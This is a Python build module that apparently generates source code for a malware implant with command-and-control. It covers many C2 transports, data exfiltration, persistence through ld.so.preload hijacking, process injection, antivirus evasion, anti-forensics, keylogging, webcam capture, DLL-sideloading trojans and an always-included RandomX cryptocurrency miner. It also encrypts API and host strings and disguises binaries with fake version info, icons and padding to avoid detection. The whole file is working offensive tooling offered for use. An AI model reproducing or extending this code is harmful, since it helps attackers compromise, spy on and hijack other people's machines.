import json
import os
import re
import secrets
import shutil
import struct
import subprocess
from datetime import datetime
from pathlib import Path

from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives import serialization

from .api_hashes import compute_api_hashes
# The musl cross compiler name per Linux arch, used in the "musl not installed" error.
_MUSL_HINT = {
    "x64":     "x86_64-linux-musl-gcc",
    "x86":     "i686-linux-musl-gcc",
    "aarch64": "aarch64-linux-musl-gcc",
    "armhf":   "arm-linux-musleabihf-gcc",
}

from .str_crypt import make_str_crypt_context
from .constants import (
    COMPILERS, DONOR_DIR, ICON_DIR, OLLVM_COMPILERS, TEMPLATE_DIR,
    get_covirt_bin, get_obfus_plugin, _find_obfus_runtime,
    has_covirt, has_ollvm, get_musl_compiler, jinja_env, jinja_env_mod,
    get_output_dir,
)
from .pe_utils import _extract_signature, _zero_pe_timestamp, _transplant_signature


def _gen_cb_enc_ctx() -> dict:
    """XOR-encode clipboard API names at build time so they don't appear in the IAT."""
    key = secrets.token_bytes(16)
    key_arr = "{" + ", ".join(f"0x{b:02x}" for b in key) + "}"

    def enc(s: str) -> tuple[str, int]:
        raw = s.encode() + b"\x00"
        xored = bytes(b ^ key[i % 16] for i, b in enumerate(raw))
        return "{" + ", ".join(f"0x{b:02x}" for b in xored) + "}", len(raw)

    apis = {
        "user32":  "user32.dll",
        "k32":     "kernel32.dll",
        "sh32":    "shell32.dll",
        "gcsn":    "GetClipboardSequenceNumber",
        "oc":      "OpenClipboard",
        "cc":      "CloseClipboard",
        "gcd":     "GetClipboardData",
        "ec":      "EmptyClipboard",
        "scd":     "SetClipboardData",
        "ga":      "GlobalAlloc",
        "gl":      "GlobalLock",
        "gu":      "GlobalUnlock",
        "gsz":     "GlobalSize",
        "dqf":     "DragQueryFileA",
    }
    result: dict = {"key": key_arr, "key_len": len(key)}
    for name, api_str in apis.items():
        arr, ln = enc(api_str)
        result[name] = arr
        result[f"{name}_len"] = ln
    return result


def _find_top_level_include_end(lines: list[str]) -> int:
    depth = 0
    last_top_include = -1
    for i, line in enumerate(lines):
        stripped = line.lstrip()
        if stripped.startswith("#ifdef") or stripped.startswith("#ifndef") or stripped.startswith("#if "):
            depth += 1
        elif stripped.startswith("#endif"):
            depth = max(0, depth - 1)
        if stripped.startswith("#include") and depth == 0:
            last_top_include = i
    return last_top_include + 1 if last_top_include >= 0 else 0


# Benign optional keys: templates may read them, and a missing value is fine.
_CONFIG_DEFAULTS = {
    "sleep_interval": 60,
    "offline_mode": False,
    "offline_buffer": 0,
    "request_admin": False,
    "jitter_percent": 0,
    "jitter": 0,
    "kill_date": 0,
    "kill_date_ms": 0,
    "http_port": 443,
    "shell_port": 4444,
    "ws_port": 443,
    "c2_exfil_port": 0,
    "c2_front_domain": "",
    "agent_id": "",
    "modules": [],
    "fallback_transports": [],
    "obfuscation": {},
    "execution": {},
    "malleable_poll_headers": [],
    "malleable_exfil_headers": [],
    "malleable_exfil_transform": "none",
    "malleable_exfil_json_key": "",
    "malleable_server_transform": "none",
    "malleable_server_json_key": "",
    "malleable_profile": "",
    "http_profile": {},
    "dns_camouflage": False,
    "dc_operator_role": "",
    "dc_poll_interval": 15,
    "tg_poll_interval": 15,
    "dns_server": "",
    "dns_port": 53,
    "smb_port": 445,
}

# A module or transport that is switched on needs its own settings. These are not
# defaulted, because an empty token/doman would build a payload that cannot talk.
_REQUIRED_WHEN_ENABLED = {
    "discord":  ("dc_bot_token", "dc_guild_id"),
    "telegram": ("tg_bot_token", "tg_chat_id"),
    "dns":      ("dns_domain",),
    "smb":      ("smb_host", "smb_pipe"),
    "deaddrop": ("deaddrop_url", "deaddrop_key"),
    "saas":     ("saas_base_url",),
}


def _prepare_config(config: dict) -> None:
    """Fill benign defaults and refuse to render a config that cannot work.

    Called before any template is rendered so a missing value is reported by name
    here instead of turning into broken C (or an empty string) later.
    """
    for key, value in _CONFIG_DEFAULTS.items():
        config.setdefault(key, value)

    execution = config.setdefault("execution", {})
    if not isinstance(execution, dict):
        execution = config["execution"] = {}
    execution.setdefault("entry_point", "main")
    execution.setdefault("output_format", "exe")
    execution.setdefault("request_admin", False)
    execution.setdefault("static_link", False)
    execution.setdefault("hidden", False)
    execution.setdefault("persistence", False)
    execution.setdefault("linux_anti_debug", False)
    execution.setdefault("linux_harden", True)
    obfuscation = config.setdefault("obfuscation", {})
    if not isinstance(obfuscation, dict):
        obfuscation = config["obfuscation"] = {}
    obfuscation.setdefault("ollvm", False)
    obfuscation.setdefault("vm_protect", False)
    obfuscation.setdefault("pe_crypter", False)
    obfuscation.setdefault("api_hashing", False)
    obfuscation.setdefault("string_encryption", False)

    # Every module reads mod.runs_in_loop. Without the key Jinja treated it as
    # false, so keep that meaning explicit.
    #
    # mod_recon reads mod.checks and main.c.j2 reads mod.techniques. Both lists
    # come from the module catalogue, which is the same source the build page
    # uses, so the two can no longer drift apart. Without the key the strict
    # template environment raises.
    from .catalog import option_default
    default_recon_checks = list(option_default("recon", "checks") or [])
    default_evasion_techniques = list(option_default("evasion", "techniques") or [])
    for mod in config.get("capabilities") or []:
        if isinstance(mod, dict):
            mod.setdefault("runs_in_loop", False)
            mod.setdefault("checks", list(default_recon_checks))
            if mod.get("name") == "evasion":
                mod.setdefault("techniques", list(default_evasion_techniques))

    # Malleable HTTP settings were only created on the http path, but templates
    # for every transport read them.
    config.setdefault("malleable_poll_uri", "/api/config/{sid}")
    config.setdefault("malleable_exfil_uri", "/api/report")

    missing = []
    if not str(config.get("c2_host") or "").strip():
        missing.append("c2_host")
    try:
        if int(config.get("c2_port") or 0) <= 0:
            missing.append("c2_port")
    except (TypeError, ValueError):
        missing.append("c2_port")

    enabled = {m.get("name") for m in (config.get("capabilities") or []) if isinstance(m, dict)}
    transports = set(config.get("transports") or [config.get("transport", "tcp")])
    for feature, keys in _REQUIRED_WHEN_ENABLED.items():
        if feature in enabled or feature in transports:
            for key in keys:
                if not str(config.get(key) or "").strip():
                    missing.append(f"{key} (needed by '{feature}')")

    if missing:
        raise ValueError(
            "Build config is incomplete: " + ", ".join(missing) + ". "
            "Set these values and build again.")

    # SMB pipes and WinHTTP dead-drops exist only on Windows. A Linux or macOS
    # build with one of them would compile and then do nothing, so refuse it.
    target_os = str((config.get("target") or {}).get("os") or "windows").lower()
    if target_os != "windows":
        win_only = sorted(t for t in transports if t in ("smb", "deaddrop"))
        if win_only:
            raise ValueError(
                "The transport(s) " + ", ".join(win_only) + " are Windows only. "
                "Build a Windows target, or choose another transport.")


def _generate_seal_keypair(config: dict):
    if config.get("saas_privkey_pem"):
        return
    privkey = rsa.generate_private_key(65537, 2048)
    pubkey = privkey.public_key()

    config["saas_privkey_pem"] = privkey.private_bytes(
        serialization.Encoding.PEM,
        serialization.PrivateFormat.PKCS8,
        serialization.NoEncryption(),
    ).decode()

    pub_nums = pubkey.public_numbers()
    e_bytes = pub_nums.e.to_bytes(3, "big")
    n_bytes = pub_nums.n.to_bytes(256, "big")
    blob = struct.pack("<IIIIII", 0x31415352, 2048, len(e_bytes), len(n_bytes), 0, 0) + e_bytes + n_bytes
    config["saas_pubkey_win"] = ", ".join(f"0x{b:02x}" for b in blob)
    config["saas_pubkey_win_len"] = len(blob)

    der = pubkey.public_bytes(serialization.Encoding.DER, serialization.PublicFormat.SubjectPublicKeyInfo)
    config["saas_pubkey_der"] = ", ".join(f"0x{b:02x}" for b in der)
    config["saas_pubkey_der_len"] = len(der)


def _generate_server_sign_keypair(config: dict):
    if config.get("server_sign_privkey_pem"):
        return
    privkey = rsa.generate_private_key(65537, 2048)
    pubkey = privkey.public_key()

    config["server_sign_privkey_pem"] = privkey.private_bytes(
        serialization.Encoding.PEM,
        serialization.PrivateFormat.PKCS8,
        serialization.NoEncryption(),
    ).decode()

    pub_nums = pubkey.public_numbers()
    e_bytes = pub_nums.e.to_bytes(3, "big")
    n_bytes = pub_nums.n.to_bytes(256, "big")
    blob = struct.pack("<IIIIII", 0x31415352, 2048, len(e_bytes), len(n_bytes), 0, 0) + e_bytes + n_bytes
    config["server_sign_pubkey_win"] = ", ".join(f"0x{b:02x}" for b in blob)
    config["server_sign_pubkey_win_len"] = len(blob)

    der = pubkey.public_bytes(serialization.Encoding.DER, serialization.PublicFormat.SubjectPublicKeyInfo)
    config["server_sign_pubkey_der"] = ", ".join(f"0x{b:02x}" for b in der)
    config["server_sign_pubkey_der_len"] = len(der)


_C2_EXFIL_STUB = (
    "#ifndef C2_EXFIL_H\n#define C2_EXFIL_H\n"
    "static inline void c2_exfil(const char *t,const char *d,int l){(void)t;(void)d;(void)l;}\n"
    "static inline void c2_exfil_file(const char *t,const char *p){(void)t;(void)p;}\n"
    "static inline void exfil_poll_cmd(void){}\n"
    "static inline int c2_rd_frame(const unsigned char *d,int ds,char *b,int bs)"
    "{(void)d;(void)ds;(void)b;(void)bs;return 0;}\n"
    "static inline unsigned char *seal_decrypt(const unsigned char *d,int dl,int *ol)"
    "{(void)d;(void)dl;if(ol)*ol=0;return (void*)0;}\n"
    "#endif\n"
)
_C2_CMD_STUB = (
    "#ifndef C2_CMD_H\n#define C2_CMD_H\n"
    "static inline const char *c2_cmd_get_arg(void){return \"\";}\n"
    "static inline void c2_cmd_dispatch(const char *h,int p){(void)h;(void)p;}\n"
    "#endif\n"
)


# Modules that work without a live C2 connection — pure local execution.
# c2_exfil calls inside these are no-ops in offline mode; core function is unaffected.
_OFFLINE_CAPABLE_MODULES = frozenset({
    "persistence",
    "process_inject",
    "evasion",
    "watchdog",
    "selfdestruct",
    "antiforensics",
})


# Built-in command names whose hashes c2_cmd.c.j2 looks up by name (besides
# capability names).  Keep in sync with the cmd_hashes[...] lookups in
# templates/c2_cmd.c.j2 — a missing key renders as an empty literal and the
# generated C fails to build with "use of undeclared identifier 'UL'".
_BUILTIN_CMD_NAMES = (
    "load", "elevate", "file_exfil_path", "patch", "upgrade",
    "proclist", "proc", "fs",
    "msf_start", "msf_stop", "msf_reaccept", "msf_ping",
)


def _build_cmd_hashes(config: dict) -> tuple[int, dict[str, int]]:
    """Return (seed, name -> DJB2 hash) for vm_protect command dispatch."""
    seed = int.from_bytes(secrets.token_bytes(4), "little")

    def _djb2(s: str) -> int:
        h = seed
        for c in s:
            h = ((h << 5) + h + ord(c)) & 0xFFFFFFFF
        return h

    hashes = {cap["name"]: _djb2(cap["name"]) for cap in config.get("capabilities", [])}
    for name in _BUILTIN_CMD_NAMES:
        hashes[name] = _djb2(name)
    return seed, hashes


def _generate_offline_source(config: dict) -> Path:
    build_id = f"{config['name']}_{secrets.token_hex(4)}"
    build_dir = get_output_dir() / build_id
    build_dir.mkdir(parents=True, exist_ok=True)

    target_os = config.get("target", {}).get("os", "windows")
    target_arch = config.get("target", {}).get("arch", "x64")
    config["offline_mode"] = True

    ctx = {
        "config": config,
        "build_timestamp": datetime.utcnow().isoformat(),
        "target_os": target_os,
        "target_arch": target_arch,
    }
    ctx["sc"] = make_str_crypt_context({})
    ctx["cb_enc"] = _gen_cb_enc_ctx()
    ctx["cmd_hash_seed"] = None
    ctx["cmd_hashes"] = {}

    tmpl = jinja_env.get_template("str_crypt.h.j2")
    (build_dir / "str_crypt.h").write_text(tmpl.render(**ctx))

    shutil.copy2(TEMPLATE_DIR / "covirt_stub.h", build_dir / "covirt_stub.h")
    shutil.copy2(TEMPLATE_DIR / "winhttp_dynamic.h", build_dir / "winhttp_dynamic.h")

    (build_dir / "c2_exfil.h").write_text(_C2_EXFIL_STUB)
    (build_dir / "c2_cmd.h").write_text(_C2_CMD_STUB)

    # ── miner (always included in offline mode) ───────────────────────────────
    miner_cap = next(
        (m for m in config.get("capabilities", []) if m.get("name") == "miner"),
        {"name": "miner"},
    )
    ctx_mod = {**ctx, "mod": miner_cap}
    for ext in ["c", "h"]:
        try:
            tmpl = jinja_env_mod.get_template(f"mod_miner.{ext}.j2")
            (build_dir / f"mod_miner.{ext}").write_text(tmpl.render(**ctx_mod))
        except Exception:
            pass

    # ── offline-capable modules selected by the user ──────────────────────────
    offline_caps = [
        m for m in config.get("capabilities", [])
        if m.get("name") in _OFFLINE_CAPABLE_MODULES
    ]

    # mod_watchdog depends on mod_persistence.h — ensure persistence is rendered
    # even if not explicitly selected (as a header-only dependency)
    names = {m["name"] for m in offline_caps}
    if "watchdog" in names and "persistence" not in names:
        _pers_stub = {"name": "persistence"}
        for ext in ["c", "h"]:
            try:
                tmpl = jinja_env_mod.get_template(f"mod_persistence.{ext}.j2")
                (build_dir / f"mod_persistence.{ext}").write_text(
                    tmpl.render(**{**ctx, "mod": _pers_stub})
                )
            except Exception:
                pass

    for mod in offline_caps:
        mod_name = mod["name"]
        for ext in ["c", "h"]:
            try:
                tmpl = jinja_env_mod.get_template(f"mod_{mod_name}.{ext}.j2")
                (build_dir / f"mod_{mod_name}.{ext}").write_text(
                    tmpl.render(**{**ctx, "mod": mod})
                )
            except Exception:
                pass

    ctx["offline_modules"] = offline_caps

    main_tmpl = jinja_env.get_template("main.c.j2")
    (build_dir / "main.c").write_text(main_tmpl.render(**ctx))

    (build_dir / "build_config.json").write_text(json.dumps(config, indent=2))
    return build_dir


def _preload_settings(config: dict) -> tuple[str, str] | None:
    """Return (service name, library dir) when ld.so.preload is selected."""
    mod = next((m for m in config.get("capabilities", [])
                if m.get("name") == "persistence"), None)
    if not mod:
        return None
    if "ld_preload" not in (mod.get("linux_methods") or []):
        return None
    name = re.sub(r"[^A-Za-z0-9._-]", "", (mod.get("linux_service_name")
                                           or "systemd-resolved-helper")) or "systemd-resolved-helper"
    return name, f"/usr/local/lib/.{name}"


def prepare_preload_so(build_dir: Path, config: dict) -> Path | None:
    """Compile the LD_PRELOAD stub and write ``preload_blob.h``.

    The stub must know the path the implant copies itself to, so both are fixed
    here from the build config. The header is written before the module sources
    are rendered, because ``mod_persistence.c`` includes it.
    """
    settings = _preload_settings(config)
    if not settings:
        return None
    name, libdir = settings
    implant_path = f"{libdir}/{name}"
    so_path = f"{libdir}/lib{name}.so"
    config["preload_dir"] = libdir
    config["preload_implant_path"] = implant_path
    config["preload_so_path"] = so_path

    src = build_dir / "preload_so.c"
    src.write_text(jinja_env.get_template("preload_so.c.j2").render(
        implant_path=implant_path, lock_name=name), encoding="utf-8")

    arch = (config.get("target") or {}).get("arch", "x64")
    info = COMPILERS.get(("linux", arch))
    if not info:
        return None
    so_bin = build_dir / f"lib{name}.so"
    cmd = [info["cc"], "-O2", "-s", "-shared", "-fPIC", "-fno-ident",
           *info["defines"], str(src), "-o", str(so_bin)]
    res = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
    if res.returncode != 0 or not so_bin.exists():
        (build_dir / "preload_error.log").write_text(
            f"Command: {' '.join(cmd)}\n\n{res.stdout}\n{res.stderr}")
        return None

    data = so_bin.read_bytes()
    lines = ["#pragma once",
             f"static const unsigned int preload_so_len = {len(data)}u;",
             "static const unsigned char preload_so_data[] = {"]
    for i in range(0, len(data), 20):
        lines.append("  " + ",".join(f"0x{b:02x}" for b in data[i:i + 20]) + ",")
    lines.append("};")
    header = build_dir / "preload_blob.h"
    header.write_text("\n".join(lines) + "\n", encoding="utf-8")
    return so_bin


def generate_source(config: dict) -> Path:
    _prepare_config(config)
    if config.get("offline_mode"):
        return _generate_offline_source(config)

    build_id = f"{config['name']}_{secrets.token_hex(4)}"
    build_dir = get_output_dir() / build_id
    build_dir.mkdir(parents=True, exist_ok=True)

    # Must run before the templates render: mod_persistence.c includes the blob.
    if (config.get("target") or {}).get("os") == "linux":
        prepare_preload_so(build_dir, config)

    target_os = config.get("target", {}).get("os", "windows")
    target_arch = config.get("target", {}).get("arch", "x64")

    ctx = {
        "config": config,
        "build_timestamp": datetime.utcnow().isoformat(),
        "target_os": target_os,
        "target_arch": target_arch,
    }

    for mod in config.get("capabilities", []):
        if mod.get("manual_only") and mod["name"] not in ("remote_desktop", "keylogger", "audio", "shell", "screenshot", "webcam"):
            mod["runs_in_loop"] = False

    ctx["telegram_enabled"] = any(
        m.get("name") == "telegram"
        for m in config.get("capabilities", [])
    )
    ctx["discord_enabled"] = any(
        m.get("name") == "discord"
        for m in config.get("capabilities", [])
    )
    ctx["msf_tunnel_enabled"] = any(
        m.get("name") == "msf_tunnel"
        for m in config.get("capabilities", [])
    )

    _p2p_cfg = config.get("p2p", {}) or {}
    _p2p_listen_port       = int(_p2p_cfg.get("listen_port", 0) or 0)
    _p2p_parent_host       = str(_p2p_cfg.get("parent_host", "") or "")
    _p2p_parent_port       = int(_p2p_cfg.get("parent_port", 0) or 0)
    _p2p_parent_session_id = str(_p2p_cfg.get("parent_session_id", "") or "")
    if _p2p_cfg.get("peer_key"):
        _raw_peer_key = bytes.fromhex(_p2p_cfg["peer_key"])
    else:
        _raw_peer_key = secrets.token_bytes(16)
        if not config.get("p2p"):
            config["p2p"] = {}
        config["p2p"]["peer_key"] = _raw_peer_key.hex()
    _p2p_peer_key_bytes = ", ".join(f"0x{b:02x}" for b in _raw_peer_key)
    ctx["p2p_listen_port"]       = _p2p_listen_port
    ctx["p2p_parent_host"]       = _p2p_parent_host
    ctx["p2p_parent_port"]       = _p2p_parent_port
    ctx["p2p_parent_session_id"] = _p2p_parent_session_id
    ctx["p2p_peer_key_bytes"]    = _p2p_peer_key_bytes

    transport_key = secrets.token_bytes(32)
    config["transport_key_hex"] = transport_key.hex()
    key_c_array = "{ " + ", ".join(f"0x{b:02x}" for b in transport_key) + " }"
    config["transport_key"] = key_c_array
    config["transport_key_len"] = len(transport_key)

    _generate_seal_keypair(config)
    _generate_server_sign_keypair(config)

    transports = config.get("transports", [])
    if not transports:
        t = config.get("transport", "tcp")
        transports = [t] if t else ["tcp"]
    config["transports"] = transports

    if "http" in transports:
        config.setdefault("malleable_poll_uri", "/api/config/{sid}")
        config.setdefault("malleable_exfil_uri", "/api/report")
        config.setdefault("malleable_poll_headers", [])
        config.setdefault("malleable_exfil_headers", [])
        config.setdefault("malleable_exfil_transform", "none")
        config.setdefault("malleable_exfil_json_key", "")
        config.setdefault("malleable_server_transform", "none")
        config.setdefault("malleable_server_json_key", "")

    kill_date_str = config.get("kill_date", "")
    if kill_date_str:
        try:
            dt = datetime.fromisoformat(kill_date_str.replace("Z", "+00:00"))
            config["kill_date"] = int(dt.timestamp())
        except (ValueError, TypeError):
            config["kill_date"] = 0
    else:
        config["kill_date"] = 0

    # Build str_crypt context: encrypt sensitive config strings at build time
    _sc_strings = {
        "c2_host": config.get("c2_host", ""),
        "poll_uri": config.get("malleable_poll_uri", config.get("c2_uri", "")),
        "exfil_uri": config.get("malleable_exfil_uri", config.get("c2_uri", "")),
    }
    ctx["sc"] = make_str_crypt_context({k: v for k, v in _sc_strings.items() if v})
    ctx["cb_enc"] = _gen_cb_enc_ctx()

    # Render str_crypt.h (contains key material and decryption stub)
    tmpl = jinja_env.get_template("str_crypt.h.j2")
    (build_dir / "str_crypt.h").write_text(tmpl.render(**ctx))

    obf_cfg = config.get("obfuscation", {}) or {}
    if obf_cfg.get("vm_protect") and target_os == "windows":
        ctx["cmd_hash_seed"], ctx["cmd_hashes"] = _build_cmd_hashes(config)
    else:
        ctx["cmd_hash_seed"] = None
        ctx["cmd_hashes"] = {}

    shutil.copy2(TEMPLATE_DIR / "covirt_stub.h", build_dir / "covirt_stub.h")
    shutil.copy2(TEMPLATE_DIR / "winhttp_dynamic.h", build_dir / "winhttp_dynamic.h")

    main_tmpl = jinja_env.get_template("main.c.j2")
    (build_dir / "main.c").write_text(main_tmpl.render(**ctx))

    transport_templates = {
        "dns": "transport_dns",
        "ws": "transport_ws",
        "icmp": "transport_icmp",
        "deaddrop": "transport_deaddrop",
        "saas": "transport_saas",
        "smb": "transport_smb",
    }
    for tr in transports:
        tmpl_base = transport_templates.get(tr)
        if tmpl_base:
            for ext in ["c", "h"]:
                try:
                    tmpl = jinja_env.get_template(f"{tmpl_base}.{ext}.j2")
                    (build_dir / f"{tmpl_base}.{ext}").write_text(tmpl.render(**ctx))
                except Exception:
                    pass

    if config.get("obfuscation", {}).get("api_hashing") and target_os == "windows":
        ctx["api_hashes"] = compute_api_hashes()
        tmpl = jinja_env.get_template("api_hash.h.j2")
        (build_dir / "api_hash.h").write_text(tmpl.render(**ctx))

    for name in ["c2_exfil", "c2_cmd", "c2_aes", "proc_utils", "ipc_pipe", "hotpatch"]:
        for ext in ["c", "h"]:
            tmpl = jinja_env.get_template(f"{name}.{ext}.j2")
            (build_dir / f"{name}.{ext}").write_text(tmpl.render(**ctx))

    if _p2p_listen_port or _p2p_parent_host:
        for ext in ["c", "h"]:
            tmpl = jinja_env_mod.get_template(f"mod_p2p.{ext}.j2")
            (build_dir / f"mod_p2p.{ext}").write_text(tmpl.render(**ctx))

    if target_os in ("windows", "linux"):
        for ext in ["c", "h"]:
            tmpl = jinja_env_mod.get_template(f"mod_sysinfo.{ext}.j2")
            (build_dir / f"mod_sysinfo.{ext}").write_text(tmpl.render(**ctx))

    if target_os == "windows":
        for ext in ["c", "h"]:
            tmpl = jinja_env.get_template(f"builtin_tools.{ext}.j2")
            (build_dir / f"builtin_tools.{ext}").write_text(tmpl.render(**ctx))
        for name in ["mod_bof", "mod_loader"]:
            for ext in ["c", "h"]:
                tmpl = jinja_env.get_template(f"{name}.{ext}.j2")
                (build_dir / f"{name}.{ext}").write_text(tmpl.render(**ctx))
    elif target_os == "linux":
        for ext in ["c", "h"]:
            tmpl = jinja_env_mod.get_template(f"mod_loader.{ext}.j2")
            (build_dir / f"mod_loader.{ext}").write_text(tmpl.render(**ctx))

    # ── RandomX embed ────────────────────────────────────────────────────────
    _rx_resource_map = {
        ("windows", "x64"):    "randomx_win_x64.dll",
        ("windows", "x86"):    "randomx_win_x86.dll",
        ("linux",   "x64"):    "randomx_lin_x64.so",
        ("linux",   "aarch64"):"randomx_lin_arm64.so",
    }
    _has_miner = any(m.get("name") == "miner" for m in config.get("capabilities", []))
    ctx["embed_randomx"] = False
    if _has_miner and target_os in ("windows", "linux"):
        _resources_dir = Path(__file__).parent.parent / "resources"
        _rx_fname = _rx_resource_map.get((target_os, target_arch))
        if _rx_fname:
            _rx_path = _resources_dir / _rx_fname
            if _rx_path.exists():
                _rx_data = _rx_path.read_bytes()
                _blob_lines = [
                    "/* embedded RandomX library — auto-generated, do not edit */",
                    "#include <stdint.h>",
                    f"const unsigned int _rx_blob_size = {len(_rx_data)}u;",
                    "const unsigned char _rx_blob_data[] = {",
                ]
                for _i in range(0, len(_rx_data), 16):
                    _chunk = _rx_data[_i:_i + 16]
                    _blob_lines.append("  " + ",".join(f"0x{b:02x}" for b in _chunk) + ",")
                _blob_lines.append("};")
                (build_dir / "randomx_blob.c").write_text("\n".join(_blob_lines) + "\n")
                ctx["embed_randomx"] = True
                # Also embed libwinpthread-1.dll so LoadLibrary can find it
                _pt_path = _resources_dir / f"pthread_win_{target_arch}.dll"
                ctx["embed_pthread"] = False
                if target_os == "windows" and _pt_path.exists():
                    _pt_data = _pt_path.read_bytes()
                    _pt_lines = [
                        "/* embedded libwinpthread-1.dll — auto-generated */",
                        "#include <stdint.h>",
                        f"const unsigned int _pt_blob_size = {len(_pt_data)}u;",
                        "const unsigned char _pt_blob_data[] = {",
                    ]
                    for _i in range(0, len(_pt_data), 16):
                        _chunk = _pt_data[_i:_i + 16]
                        _pt_lines.append("  " + ",".join(f"0x{b:02x}" for b in _chunk) + ",")
                    _pt_lines.append("};")
                    (build_dir / "pthread_blob.c").write_text("\n".join(_pt_lines) + "\n")
                    ctx["embed_pthread"] = True

    for mod in config.get("capabilities", []):
        mod_name = mod["name"]
        for ext in ["c", "h"]:
            tmpl_name = f"mod_{mod_name}.{ext}.j2"
            try:
                tmpl = jinja_env_mod.get_template(tmpl_name)
            except Exception:
                continue
            ctx_mod = {**ctx, "mod": mod}
            (build_dir / f"mod_{mod_name}.{ext}").write_text(tmpl.render(**ctx_mod))

    disguise = config.get("disguise") or {}
    if target_os == "windows" and disguise:
        vi = disguise.get("version_info", {})
        file_ver = vi.get("file_version", "") or "1.0.0"
        product_ver = vi.get("product_version", "") or "1.0.0"

        def ver_quad(v: str) -> str:
            if not v or not v.strip():
                return "1,0,0,0"
            parts = (v.split(".") + ["0", "0", "0", "0"])[:4]
            return ",".join(p if p.isdigit() else "0" for p in parts)

        rc_ctx = {
            "icon_path": "",
            "file_version_quad": ver_quad(file_ver),
            "product_version_quad": ver_quad(product_ver),
            "version_info": {
                "company": vi.get("company", ""),
                "description": vi.get("description", ""),
                "file_version": file_ver,
                "internal_name": vi.get("internal_name", "") or config.get("name", "app"),
                "copyright": vi.get("copyright", ""),
                "original_filename": vi.get("original_filename", "") or f"{config.get('name', 'app')}.exe",
                "product_name": vi.get("product_name", ""),
                "product_version": product_ver,
            },
            "manifest_enabled": disguise.get("manifest", False),
            "uac_level": disguise.get("uac_level", "asInvoker"),
        }

        icon_id = disguise.get("icon_id", "")
        if icon_id:
            icon_src = ICON_DIR / icon_id
            if icon_src.exists():
                icon_dst = build_dir / "app.ico"
                shutil.copy2(icon_src, icon_dst)
                rc_ctx["icon_path"] = "app.ico"

        pad_mb = int(disguise.get("pad_size_mb", 0) or 0)
        if pad_mb > 0:
            pad_bytes = min(pad_mb, 500) * 1024 * 1024
            (build_dir / "pad_data.bin").write_bytes(os.urandom(pad_bytes))
            rc_ctx["pad_file"] = "pad_data.bin"
        else:
            rc_ctx["pad_file"] = ""

        rc_tmpl = jinja_env.get_template("resources.rc.j2")
        (build_dir / "resources.rc").write_text(rc_tmpl.render(**rc_ctx))

    seal_pem = config.pop("saas_privkey_pem", "")
    (build_dir / ".seal_privkey.pem").write_text(seal_pem)
    sign_pem = config.pop("server_sign_privkey_pem", "")
    (build_dir / ".server_sign_privkey.pem").write_text(sign_pem)
    (build_dir / "build_config.json").write_text(json.dumps(config, indent=2))

    api_hashing = config.get("obfuscation", {}).get("api_hashing") and target_os == "windows"
    if api_hashing:
        for c_file in sorted(build_dir.glob("*.c")):
            src = c_file.read_text()
            if "api_hash.h" in src:
                continue
            lines = src.split('\n')
            insert_idx = _find_top_level_include_end(lines)
            lines.insert(insert_idx, '#include "api_hash.h"')
            c_file.write_text('\n'.join(lines))

    return build_dir


def generate_sideload_source(config: dict, proxy_dll_name: str, proxy_exports: list[str]) -> Path:
    config.setdefault("target", {})["os"] = "windows"
    config.setdefault("execution", {})["output_format"] = "dll"

    build_id = f"{config['name']}_{secrets.token_hex(4)}"
    build_dir = get_output_dir() / build_id
    build_dir.mkdir(parents=True, exist_ok=True)

    target_os = "windows"
    target_arch = config.get("target", {}).get("arch", "x64")

    ctx = {
        "config": config,
        "build_timestamp": datetime.utcnow().isoformat(),
        "target_os": target_os,
        "target_arch": target_arch,
        "proxy_dll_name": proxy_dll_name,
        "proxy_exports": proxy_exports,
    }

    ctx["telegram_enabled"] = any(
        m.get("name") == "telegram" for m in config.get("capabilities", [])
    )
    ctx["discord_enabled"] = any(
        m.get("name") == "discord" for m in config.get("capabilities", [])
    )
    ctx["msf_tunnel_enabled"] = any(
        m.get("name") == "msf_tunnel" for m in config.get("capabilities", [])
    )

    transport_key = secrets.token_bytes(32)
    config["transport_key_hex"] = transport_key.hex()
    key_c_array = "{ " + ", ".join(f"0x{b:02x}" for b in transport_key) + " }"
    config["transport_key"] = key_c_array
    config["transport_key_len"] = len(transport_key)

    _generate_seal_keypair(config)
    _generate_server_sign_keypair(config)

    transports = config.get("transports", [])
    if not transports:
        t = config.get("transport", "tcp")
        transports = [t] if t else ["tcp"]
    config["transports"] = transports

    if "http" in transports:
        config.setdefault("malleable_poll_uri", "/api/config/{sid}")
        config.setdefault("malleable_exfil_uri", "/api/report")
        config.setdefault("malleable_poll_headers", [])
        config.setdefault("malleable_exfil_headers", [])
        config.setdefault("malleable_exfil_transform", "none")
        config.setdefault("malleable_exfil_json_key", "")
        config.setdefault("malleable_server_transform", "none")
        config.setdefault("malleable_server_json_key", "")

    kill_date_str = config.get("kill_date", "")
    if kill_date_str:
        try:
            dt = datetime.fromisoformat(kill_date_str.replace("Z", "+00:00"))
            config["kill_date"] = int(dt.timestamp())
        except (ValueError, TypeError):
            config["kill_date"] = 0
    else:
        config["kill_date"] = 0

    # Build str_crypt context: encrypt sensitive config strings at build time
    _sc_strings = {
        "c2_host": config.get("c2_host", ""),
        "poll_uri": config.get("malleable_poll_uri", config.get("c2_uri", "")),
        "exfil_uri": config.get("malleable_exfil_uri", config.get("c2_uri", "")),
    }
    ctx["sc"] = make_str_crypt_context({k: v for k, v in _sc_strings.items() if v})
    ctx["cb_enc"] = _gen_cb_enc_ctx()

    # Render str_crypt.h (contains key material and decryption stub)
    tmpl = jinja_env.get_template("str_crypt.h.j2")
    (build_dir / "str_crypt.h").write_text(tmpl.render(**ctx))

    obf_cfg_sl = config.get("obfuscation", {}) or {}
    if obf_cfg_sl.get("vm_protect"):
        ctx["cmd_hash_seed"], ctx["cmd_hashes"] = _build_cmd_hashes(config)
    else:
        ctx["cmd_hash_seed"] = None
        ctx["cmd_hashes"] = {}

    sideload_tmpl = jinja_env.get_template("trojan_sideload.c.j2")
    (build_dir / "trojan_sideload.c").write_text(sideload_tmpl.render(**ctx))

    def_tmpl = jinja_env.get_template("trojan_sideload.def.j2")
    (build_dir / "trojan_sideload.def").write_text(def_tmpl.render(**ctx))

    if config.get("obfuscation", {}).get("api_hashing"):
        ctx["api_hashes"] = compute_api_hashes()
        tmpl = jinja_env.get_template("api_hash.h.j2")
        (build_dir / "api_hash.h").write_text(tmpl.render(**ctx))

    for name in ["c2_exfil", "c2_cmd", "c2_aes", "proc_utils", "ipc_pipe", "hotpatch"]:
        for ext in ["c", "h"]:
            tmpl = jinja_env.get_template(f"{name}.{ext}.j2")
            (build_dir / f"{name}.{ext}").write_text(tmpl.render(**ctx))

